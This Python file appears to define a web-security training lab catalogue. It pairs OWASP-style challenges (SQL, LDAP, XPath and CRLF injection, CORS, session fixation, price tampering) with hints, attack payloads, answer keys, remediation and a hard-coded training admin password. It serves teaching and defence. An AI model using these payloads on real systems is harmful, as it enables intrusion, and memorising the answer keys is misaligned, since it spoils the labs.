   hints=["Try methods other than GET.", "OPTIONS reveals allowed methods.", "DELETE /api/lab/missing-method-authz/record/1"],
   verify="auto",
   solution={"root_cause": "No authz on DELETE.", "vuln_code": "DELETE handler lacks auth",
             "methodology": "Send DELETE directly.", "burp": "Change method to DELETE.", "payload": "DELETE .../record/1",
             "remediation": "Authorize every method.", "secure_code": "auth(req,'admin') on DELETE",
             "walkthrough": "DELETE on the record is unprotected and returns the flag."})

# ---- A02 Security Misconfiguration ----
_c(id="cors-misconfig", owasp="A02", title="Insecure CORS - Credentialed Cross-Origin Read", difficulty="practitioner",
   objective="Show the API reflects any Origin and allows credentials.",
   scenario="An account API reflects the Origin header and sets Allow-Credentials:true.",
   target="/api/lab/cors-misconfig/account (send an Origin header)", starting="Send any Origin and inspect the CORS response headers.",
   task="Confirm the attacker origin is reflected with credentials; the response body holds the flag when a foreign Origin is reflected.",
   hints=["Add an Origin header.", "A misconfig reflects it verbatim.", "Origin: https://evil.example"],
   verify="auto",
   solution={"root_cause": "Reflected origin + credentials.", "vuln_code": "ACAO = request Origin",
             "methodology": "Send a foreign Origin.", "burp": "Add Origin header.", "payload": "Origin: https://evil.example",
             "remediation": "Allow-list origins.", "secure_code": "if origin in ALLOW", "walkthrough": "A reflected foreign Origin returns the flag."})
_c(id="dir-listing", owasp="A02", title="Directory Listing - Exposed Backup", difficulty="apprentice",
   objective="Find a sensitive file exposed by an open directory index.",
   scenario="A files directory has indexing enabled and contains a backup it shouldn't.",
   target="/api/lab/dir-listing/files/", starting="Browse the directory index.",
   task="List the directory, find the backup, read it and submit the flag.",
   hints=["Open the folder path itself.", "An index lists the files.", "Open backup.txt from the listing."],
   verify="flag",
   solution={"root_cause": "Directory indexing on.", "vuln_code": "listdir -> HTML", "methodology": "Browse the index.",
             "burp": "GET the folder.", "payload": "GET .../files/ then backup.txt", "remediation": "Disable indexing.",
             "secure_code": "403 on bare dir", "walkthrough": "The index exposes backup.txt which holds the flag."})
_c(id="default-creds", owasp="A02", title="Default Credentials - Admin Console", difficulty="apprentice",
   objective="Log into an admin console left with default credentials.",
   scenario="A newly deployed admin console still uses the vendor default login.",
   target="/api/lab/default-creds/login (POST {username,password})", starting="Common vendor defaults are admin/admin, admin/password, etc.",
   task="Log in with the default credentials; the server returns the flag.",
   hints=["Try vendor defaults.", "admin/... is common.",
          "Log in as admin. This training environment's admin password is 8601 (admin / 8601), and the classic default admin / admin also works."],
   verify="auto",
   solution={"root_cause": "Default account left enabled.", "vuln_code": "seeded admin/admin", "methodology": "Try default credentials.",
             "burp": "Intercept POST /api/lab/default-creds/login in Repeater and set the body to the admin credentials.",
             "payload": '{"username": "admin", "password": "8601"}', "remediation": "Force a credential change on first login.",
             "secure_code": "no default accounts; forced rotation",
             "steps": ["Open the admin console login at /api/lab/default-creds/login.",
                       "Send a POST with the training admin credentials admin / 8601 (admin / admin also works).",
                       "A 200 response returns the flag and marks the lab solved."],
             "expected_response": '{ "authenticated": true, "flag": "FLAG{...}", "solved": true }',
             "impact": "Attackers routinely gain admin access to freshly deployed systems via unchanged default credentials.",
             "walkthrough": "The admin console accepts admin / 8601 (and admin / admin); logging in returns the flag."})
_c(id="verbose-errors", owasp="A02", title="Verbose Error Messages - Info Disclosure", difficulty="apprentice",
   objective="Trigger a verbose error that leaks internal details.",
   scenario="A lookup endpoint returns a full stack trace / internal config on bad input.",
   target="/api/lab/verbose-errors/lookup?id=", starting="Valid ids return data; malformed input errors verbosely.",
   task="Cause a verbose error and extract the flag from the leaked internals.",
   hints=["Send unexpected input types.", "Errors reveal internals here.", "id=abc (non-numeric)"],
   verify="flag",
   solution={"root_cause": "Debug error handler leaks internals.", "vuln_code": "return traceback", "methodology": "Malformed input.",
             "burp": "Fuzz id.", "payload": "id=notanumber", "remediation": "Generic errors; log server-side.",
             "secure_code": "except: 400 generic", "walkthrough": "A type error leaks a config dump containing the flag."})

# ---- A04 Cryptographic Failures ----
_c(id="ecb-pattern", owasp="A04", title="ECB Mode - Reveal Repeating Blocks", difficulty="practitioner",
   objective="Show AES-ECB leaks structure: identical plaintext blocks -> identical ciphertext blocks.",
   scenario="A token service encrypts data with AES-ECB and returns the hex.",
   target="/api/lab/ecb-pattern/encrypt (POST {plaintext})", starting="Submit plaintext; observe the ciphertext block structure.",
   task="Submit a plaintext that produces repeated ciphertext blocks; the server confirms and returns the flag.",
   hints=["ECB encrypts each 16-byte block independently.", "Repeat a 16-byte block.", "plaintext of 32+ identical chars"],
   verify="auto",
   solution={"root_cause": "ECB mode, no IV.", "vuln_code": "ecb_encrypt", "methodology": "Repeat a block.",
             "burp": "Submit 'A'*32.", "payload": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "remediation": "AES-GCM.",
             "secure_code": "AESGCM(nonce)", "walkthrough": "Repeated plaintext blocks produce repeated ciphertext blocks; the server detects it."})
_c(id="hardcoded-key", owasp="A04", title="Hardcoded Key - Forge a Signed Token", difficulty="practitioner",
   objective="Use a leaked hardcoded signing key to forge a valid token.",
   scenario="A debug endpoint leaks the HMAC key used to sign session tokens.",
   target="/api/lab/hardcoded-key/debug, /verify (POST {token})", starting="A normal token is issued; the signing key is leaked via the debug endpoint.",
   task="Forge an admin token with the leaked key and get it accepted; the server returns the flag.",
   hints=["Find the leaked key.", "Sign your own token with it.", "HMAC-SHA256 over header.payload using the leaked key"],
   verify="auto",
   solution={"root_cause": "Hardcoded key, leaked.", "vuln_code": "KEY='leaked'", "methodology": "Forge with the key.",
             "burp": "Build token, submit.", "payload": "sign {role:admin} with leaked key", "remediation": "Secret from vault.",
             "secure_code": "key=env", "walkthrough": "The leaked key lets you forge an admin token the server accepts."})
_c(id="plaintext-store", owasp="A04", title="Plaintext Sensitive Data - Exposed PII", difficulty="apprentice",
   objective="Find sensitive data stored/returned in plaintext.",
   scenario="A profile API returns stored card/SSN data in cleartext.",
   target="/api/lab/plaintext-store/profile?user=", starting="Your profile is user=you. Another profile holds the flag in a plaintext field.",
   task="Read the plaintext sensitive field of another profile and submit the flag.",
   hints=["Look at other users' profiles.", "Fields are not encrypted.", "user=victim"],
   verify="flag",
   solution={"root_cause": "No encryption at rest; weak access.", "vuln_code": "SELECT ssn,...", "methodology": "Read other profile.",
             "burp": "Vary user=.", "payload": "user=victim", "remediation": "Encrypt + authz.", "secure_code": "decrypt+owner check",
             "walkthrough": "The victim profile's plaintext field holds the flag."})
_c(id="insecure-random", owasp="A04", title="Insecure Randomness - Predictable Token", difficulty="practitioner",
   objective="Predict a token generated by a non-cryptographic PRNG.",
   scenario="A password-reset token is produced by a clock-seeded PRNG.",
   target="/api/lab/insecure-random/issue, /redeem (POST {token})", starting="Tokens are numeric and clock-seeded.",
   task="Predict/derive a valid token and redeem it; the server returns the flag.",
   hints=["Tokens aren't cryptographically random.", "The seed is the current second.", "Reproduce the PRNG with the same seed"],
   verify="auto",
   solution={"root_cause": "time()-seeded PRNG.", "vuln_code": "random.seed(time())", "methodology": "Reproduce seed.",
             "burp": "Request issue, reproduce.", "payload": "derive token from seed", "remediation": "secrets module.",
             "secure_code": "secrets.token_urlsafe", "walkthrough": "The token is reproducible from the clock seed; redeeming it returns the flag."})

# ---- A05 Injection (additional classes) ----
_c(id="sqli-union", owasp="A05", title="SQL Injection - Union-Based Column Extraction", difficulty="practitioner",
   objective="Use UNION SELECT to extract data from another table.",
   scenario="A product search is injectable; a secrets table holds the flag.",
   target="/api/lab/sqli-union/search?q=", starting="The query selects 2 columns. A table 'secrets(name,value)' exists.",
   task="UNION-extract the secret value and submit it.",
   hints=["Find the column count.", "UNION must match it.", "q=' UNION SELECT name,value FROM secrets-- "],
   verify="flag",
   solution={"root_cause": "String-built SQL.", "vuln_code": "f\"... LIKE '%{q}%'\"", "methodology": "UNION SELECT.",
             "burp": "Repeater UNION payloads.", "payload": "' UNION SELECT name,value FROM secrets-- ", "remediation": "Parameterise.",
             "secure_code": "LIKE ?", "walkthrough": "The UNION appends the secrets table value (the flag)."})
_c(id="sqli-error", owasp="A05", title="SQL Injection - Error-Based Extraction", difficulty="practitioner",
   objective="Leak data through database error messages.",
   scenario="A lookup echoes DB errors; data can be forced into the error text.",
   target="/api/lab/sqli-error/lookup?id=", starting="Errors are returned verbatim.",
   task="Force the secret into an error message and submit it.",
   hints=["Errors are reflected.", "CAST/type errors can embed data.", "id=1 AND (SELECT CAST((SELECT value FROM secrets) AS INT))"],
   verify="flag",
   solution={"root_cause": "DB errors reflected + injectable.", "vuln_code": "except e: return str(e)",
             "methodology": "Force data into an error.", "burp": "Repeater error payloads.", "payload": "CAST((SELECT value FROM secrets) AS INT)",
             "remediation": "Parameterise; hide errors.", "secure_code": "generic error", "walkthrough": "The secret is leaked inside the DB error text."})
_c(id="ldap-injection", owasp="A05", title="LDAP Injection - Filter Bypass", difficulty="practitioner",
   objective="Bypass an LDAP search filter to reveal all entries / a privileged one.",
   scenario="A directory search concatenates input into an LDAP filter (simulated).",
   target="/api/lab/ldap-injection/search?uid=", starting="A normal uid returns one entry.",
   task="Widen the filter to reveal the service account entry and submit its flag.",
   hints=["The uid goes into the filter directly.", "*)(... reopens the filter.", "uid=*)(ou=*"],
   verify="flag",
   solution={"root_cause": "Filter built by concatenation.", "vuln_code": "(&(uid={uid}))", "methodology": "Inject filter metachars.",
             "burp": "Vary uid.", "payload": "*)(ou=*", "remediation": "Escape LDAP chars.", "secure_code": "escape_filter_chars",
             "walkthrough": "The widened filter returns the service account entry holding the flag."})
_c(id="xpath-injection", owasp="A05", title="XPath Injection - Authentication Bypass", difficulty="practitioner",
   objective="Bypass an XPath-based login with a tautology.",
   scenario="An employee login builds an XPath predicate from input (simulated).",
   target="/api/lab/xpath-injection/login (POST {user,password})", starting="The admin username is 'hr-admin'.",
   task="Authenticate as hr-admin without the password; the server returns the flag.",
   hints=["user/password go into an XPath predicate.", "' or '1'='1 is always true.", "password: x' or '1'='1"],
   verify="auto",
   solution={"root_cause": "XPath built by concatenation.", "vuln_code": "@user=.. and @pass=..", "methodology": "Tautology.",
             "burp": "Edit the password.", "payload": "x' or '1'='1", "remediation": "Parameterise XPath.",
             "secure_code": "variable binding", "walkthrough": "The tautology makes the predicate always true, returning the admin."})
_c(id="el-injection", owasp="A05", title="Expression Language Injection", difficulty="practitioner",
   objective="Evaluate a server-side expression to read app context.",
   scenario="A greeting feature evaluates ${...} expressions.",
   target="/api/lab/el-injection/render (POST {expr})", starting="${...} is evaluated with access to context.",
   task="Read the secret from context via an expression and submit it.",
   hints=["Confirm with ${7*7}.", "Context exposes a secret.", "${ secret }"],
   verify="flag",
   solution={"root_cause": "User expression evaluated.", "vuln_code": "el_eval(expr)", "methodology": "Probe then read.",
             "burp": "Vary expr.", "payload": "${ secret }", "remediation": "No EL on user input.", "secure_code": "fixed substitution",
             "walkthrough": "${ secret } evaluates to the flag."})
_c(id="header-crlf", owasp="A05", title="CRLF / Header Injection", difficulty="practitioner",
   objective="Inject a CRLF to add an extra response header.",
   scenario="A redirect endpoint copies a parameter into a response header.",
   target="/api/lab/header-crlf/redirect?next=", starting="next is placed into a header without stripping CR/LF.",
   task="Inject a header via CRLF; the server detects the injection and returns the flag.",
   hints=["Headers are separated by CRLF.", "%0d%0a encodes CRLF.", "next=/x%0d%0aX-Injected: 1"],
   verify="auto",
   solution={"root_cause": "No CR/LF stripping in headers.", "vuln_code": "Location: {next}", "methodology": "Inject %0d%0a.",
             "burp": "Vary next.", "payload": "/x%0d%0aX-Injected: 1", "remediation": "Strip CR/LF.", "secure_code": "next.replace(\\r,\\n)",
             "walkthrough": "The CRLF injects an extra header; the server detects it and awards the flag."})

# ---- A06 Insecure Design ----
_c(id="negative-amount", owasp="A06", title="Negative Transaction Amount", difficulty="apprentice",
   objective="Abuse a transfer that accepts negative amounts to gain money.",
   scenario="A transfer endpoint does not validate the sign of the amount.",
   target="/api/lab/negative-amount/transfer (POST {to,amount})", starting="Your balance is 100. Transfers reduce your balance by amount.",
   task="Use a negative amount to increase your balance over 1000; the server returns the flag.",
   hints=["What if amount is negative?", "A negative transfer reverses direction.", "amount: -5000"],
   verify="auto",
   solution={"root_cause": "No sign validation.", "vuln_code": "balance -= amount", "methodology": "Send negative amount.",
             "burp": "Set amount=-5000.", "payload": '{"to":"x","amount":-5000}', "remediation": "Reject amount<=0.",
             "secure_code": "if amount<=0: reject", "walkthrough": "A negative amount increases your balance past the threshold."})
_c(id="missing-limits", owasp="A06", title="Missing Transaction Limit", difficulty="apprentice",
   objective="Exceed a published transfer limit the server never enforces.",
   scenario="The UI shows a 5000 daily limit; the API doesn't enforce it.",
   target="/api/lab/missing-limits/transfer (POST {amount})", starting="Published limit is 5000.",
   task="Transfer far above the limit directly via the API; the server returns the flag.",
   hints=["The limit is only in the UI.", "Call the API directly.", "amount: 1000000"],
   verify="auto",
   solution={"root_cause": "Limit not enforced server-side.", "vuln_code": "no check", "methodology": "Exceed via API.",
             "burp": "Set amount huge.", "payload": '{"amount":1000000}', "remediation": "Enforce server-side.",
             "secure_code": "if amount>limit: reject", "walkthrough": "A transfer above 5000 succeeds and returns the flag."})
_c(id="workflow-bypass", owasp="A06", title="Workflow Bypass - Skip Approval", difficulty="practitioner",
   objective="Reach a final state without completing required prior steps.",
   scenario="A loan must go pending->review->approved; the approve step isn't gated on prior state.",
   target="/api/lab/workflow-bypass/apply, /approve (POST)", starting="Normally a reviewer approves after review.",
   task="Approve your own loan without the review step; the server returns the flag.",
   hints=["Steps aren't enforced in order.", "Call approve directly.", "POST /approve right after apply"],
   verify="auto",
   solution={"root_cause": "No state-transition enforcement.", "vuln_code": "approve() ignores state", "methodology": "Skip steps.",
             "burp": "Call approve directly.", "payload": "apply then approve", "remediation": "Enforce state machine.",
             "secure_code": "assert state==review", "walkthrough": "Approving without review succeeds and returns the flag."})

# ---- A07 Authentication Failures ----
_c(id="session-fixation", owasp="A07", title="Session Fixation", difficulty="practitioner",
   objective="Make the server adopt a session id you chose, before login.",
   scenario="The login does not rotate the session id at the auth boundary.",
   target="/api/lab/session-fixation/login (POST), /whoami (GET)", starting="You can set a sid cookie before logging in.",
   task="Fix a known sid, log in, and show that sid is now authenticated; the server returns the flag.",
   hints=["Set your own sid cookie first.", "The server keeps it after login.", "Cookie: sid=attacker-fixed"],
   verify="auto",
   solution={"root_cause": "No session rotation at login.", "vuln_code": "sid = cookie or new", "methodology": "Pre-set sid.",
             "burp": "Add sid cookie.", "payload": "sid=attacker-fixed", "remediation": "Rotate sid at login.",
             "secure_code": "sid=new_sid()", "walkthrough": "The pre-set sid is authenticated after login."})
_c(id="no-mfa", owasp="A07", title="Missing MFA Enforcement", difficulty="apprentice",
   objective="Reach a protected action that should require MFA but doesn't.",
   scenario="An account flagged mfa_required can still hit protected endpoints without completing MFA.",
   target="/api/lab/no-mfa/login, /transfer (POST)", starting="Login returns mfa_required=true but a token that already works.",
   task="Perform the protected transfer without completing MFA; the server returns the flag.",
   hints=["mfa_required is cosmetic.", "The token already grants access.", "Skip MFA, call transfer"],
   verify="auto",
   solution={"root_cause": "MFA not enforced before full access.", "vuln_code": "token grants all", "methodology": "Skip MFA.",
             "burp": "Call transfer with the login token.", "payload": "no MFA step", "remediation": "Gate on verified MFA.",
             "secure_code": "pre-mfa scope", "walkthrough": "The transfer works without MFA and returns the flag."})

# ---- A08 Software/Data Integrity ----
_c(id="insecure-deser", owasp="A08", title="Insecure Deserialization - Tamper a Signed-less Token", difficulty="practitioner",
   objective="Tamper with a serialized client token the server trusts without integrity checks.",
   scenario="A 'cart' token is base64 of serialized data with no signature.",
   target="/api/lab/insecure-deser/save, /restore (POST {token})", starting="Save returns a token; restore trusts it.",
   task="Tamper the token to set admin=true (or role=admin) and restore it; the server returns the flag.",
   hints=["Decode the token.", "It's not signed.", "Flip the role/admin field and re-encode"],
   verify="auto",
   solution={"root_cause": "No MAC on serialized state.", "vuln_code": "b64(serialize(d))", "methodology": "Tamper + resubmit.",
             "burp": "Decode, edit, re-encode.", "payload": "set admin true", "remediation": "HMAC-sign.",
             "secure_code": "verify hmac", "walkthrough": "The tampered token is trusted and returns the flag."})
_c(id="client-trust", owasp="A08", title="Client-Side Data Trust - Price Tampering", difficulty="apprentice",
   objective="Tamper a client-supplied price/amount the server trusts.",
   scenario="A checkout trusts the price sent by the client.",
   target="/api/lab/client-trust/checkout (POST {item,price})", starting="The client sends the item price.",
   task="Buy an item for a price you choose (e.g. 0); the server returns the flag.",
   hints=["The price comes from your request.", "Change it.", "price: 0"],
   verify="auto",
   solution={"root_cause": "Server trusts client price.", "vuln_code": "charge(body.price)", "methodology": "Change price.",
             "burp": "Edit price.", "payload": '{"price":0}', "remediation": "Look up price server-side.",
             "secure_code": "price = catalog[item]", "walkthrough": "A tampered price of 0 is accepted and returns the flag."})

# ---- A09 Logging ----
_c(id="log-injection", owasp="A09", title="Log Injection - Forge a Log Entry", difficulty="apprentice",
   objective="Inject a forged line into the application log via CRLF.",
   scenario="A client event is written to the log verbatim.",
   target="/api/lab/log-injection/event (POST {event})", starting="Your event text is logged as-is.",
   task="Inject a newline + a fake log line; the server detects the injection and returns the flag.",
   hints=["Logs are line-based.", "Embed a newline.", 'event: "ok\\nADMIN login success"'],
   verify="auto",
   solution={"root_cause": "Unsanitised log write.", "vuln_code": "write(event)", "methodology": "Embed CRLF.",
             "burp": "Send event with \\n.", "payload": "ok\\nforged", "remediation": "Escape CR/LF.", "secure_code": "replace newlines",
             "walkthrough": "The embedded newline forges a second log line; the server detects it."})

# ---- A10 Exceptional Conditions ----
_c(id="stacktrace-leak", owasp="A10", title="Stack Trace Disclosure", difficulty="apprentice",
   objective="Trigger an unhandled exception that returns a stack trace.",
   scenario="A divide endpoint doesn't handle bad input.",
   target="/api/lab/stacktrace-leak/divide?a=&b=", starting="Normal division works; a zero divisor crashes.",
   task="Trigger the unhandled error and read the flag embedded in the trace context.",
   hints=["What breaks division?", "Divide by zero.", "a=1&b=0"],
   verify="flag",
   solution={"root_cause": "Unhandled exception returns trace.", "vuln_code": "a/b", "methodology": "Divide by zero.",
             "burp": "Set b=0.", "payload": "a=1&b=0", "remediation": "Catch + generic error.", "secure_code": "except: 400",
             "walkthrough": "b=0 raises and the verbose trace reveals the flag."})
_c(id="rollback-fail", owasp="A10", title="Improper Rollback - Inconsistent State", difficulty="practitioner",
   objective="Leave the ledger inconsistent by failing a payment mid-flight.",
   scenario="A payment debits then credits in separate non-atomic steps.",
   target="/api/lab/rollback-fail/pay (POST), /reconcile (GET)", starting="A failure flag makes the credit step fail after the debit.",
   task="Trigger a half-completed payment and detect the inconsistent state; the server returns the flag.",
   hints=["Debit and credit are separate.", "Fail after the debit.", 'fail_after_debit: true'],
   verify="auto",
   solution={"root_cause": "Non-atomic money movement.", "vuln_code": "debit(); credit()", "methodology": "Fail mid-flight.",
             "burp": "Set fail_after_debit.", "payload": '{"fail_after_debit":true}', "remediation": "Atomic tx / saga.",
             "secure_code": "with tx: debit;credit", "walkthrough": "The debit commits but the credit fails, leaving an inconsistency the reconcile detects."})

BY_ID = {c["id"]: c for c in CHALLENGES}


def public_view(c, instructor=False):
    """Student-safe projection; instructor mode adds the solution block."""
    out = {k: c.get(k) for k in ("id", "owasp", "title", "difficulty", "objective", "scenario",
                                  "target", "creds", "starting", "task", "verify")}
    out["hint_count"] = len(c.get("hints", []))
    if instructor:
        out["solution"] = c.get("solution")
        out["hints"] = c.get("hints")
        out["flag"] = flag_for(c["id"])
    return out


# Admin credential documented for the training environment (used wherever a lab
# needs admin auth). Referenced in solutions and Hint 3.
ADMIN_CREDENTIAL = {"username": "admin", "password": "8601"}


def _parse_endpoint(c):
    """Best-effort (method, endpoint) from the lab's `target` string."""
    import re as _re
    sol = c.get("solution", {})
    tgt = c.get("target", "") or ""
    m = _re.search(r"\b(GET|POST|PUT|DELETE|PATCH)\b", tgt)
    method = sol.get("method") or (m.group(1) if m else "GET")
    ep = _re.search(r"/api/lab/[^\s()]+|/[a-z][\w/\-{}]*", tgt)
    endpoint = sol.get("endpoint") or (ep.group(0) if ep else c.get("target", ""))
    return method, endpoint


def build_solution(c):
    """Assemble the full 14-point Complete Solution for a lab from its metadata.
    Returned to students via GET /api/challenges/<id>/solution (hidden behind the
    'View Complete Solution' button). Viewing it never marks the lab solved."""
    sol = c.get("solution", {}) or {}
    method, endpoint = _parse_endpoint(c)
    payload = sol.get("payload", "")
    # explicit step list if the lab provides one, else a derived default sequence
    steps = sol.get("steps")
    if not steps:
        steps = [
            f"Open the target: {endpoint}",
            sol.get("methodology", "Investigate the parameter/behaviour described in the scenario."),
            (f"Send the request with this payload/body: {payload}" if payload else "Craft and send the malicious request."),
            sol.get("burp", "Use Burp Repeater to tamper and resend the request."),
            "Confirm the vulnerable behaviour in the response, then recover the FLAG.",
            "Submit the FLAG on the right-hand panel (the server validates it).",
        ]
    needs_admin = "admin" in (c.get("task", "") + c.get("scenario", "") + sol.get("methodology", "")).lower()
    return {
        "explanation": sol.get("root_cause", ""),
        "initial_state": c.get("starting", ""),
        "endpoint": endpoint,
        "method": method,
        "headers": sol.get("headers", {"Content-Type": "application/json"} if method in ("POST", "PUT", "PATCH") else {}),
        "payload": payload,
        "steps": steps,
        "burp": sol.get("burp", ""),
        "expected_response": sol.get("expected_response", "A 200/201 response containing the FLAG or confirming the exploit; the lab status becomes 'solved' server-side."),
        "verify": sol.get("verify_text", "Re-open the lab; its status shows 'solved'. For flag-verify labs, the recovered FLAG is accepted by /submit."),
        "retrieve_flag": sol.get("retrieve_flag", "The exploit response includes the FLAG (auto-verify labs), or you extract it and submit it (flag labs)."),
        "walkthrough": sol.get("walkthrough", ""),
        "root_cause": sol.get("root_cause", ""),
        "remediation": sol.get("remediation", ""),
        "secure_code": sol.get("secure_code", ""),
        "vulnerable_code": sol.get("vuln_code", ""),
        "impact": sol.get("impact", "An attacker could exploit this to compromise confidentiality, integrity, or availability in a real banking application."),
        "admin_credential": ADMIN_CREDENTIAL if needs_admin else None,
    }
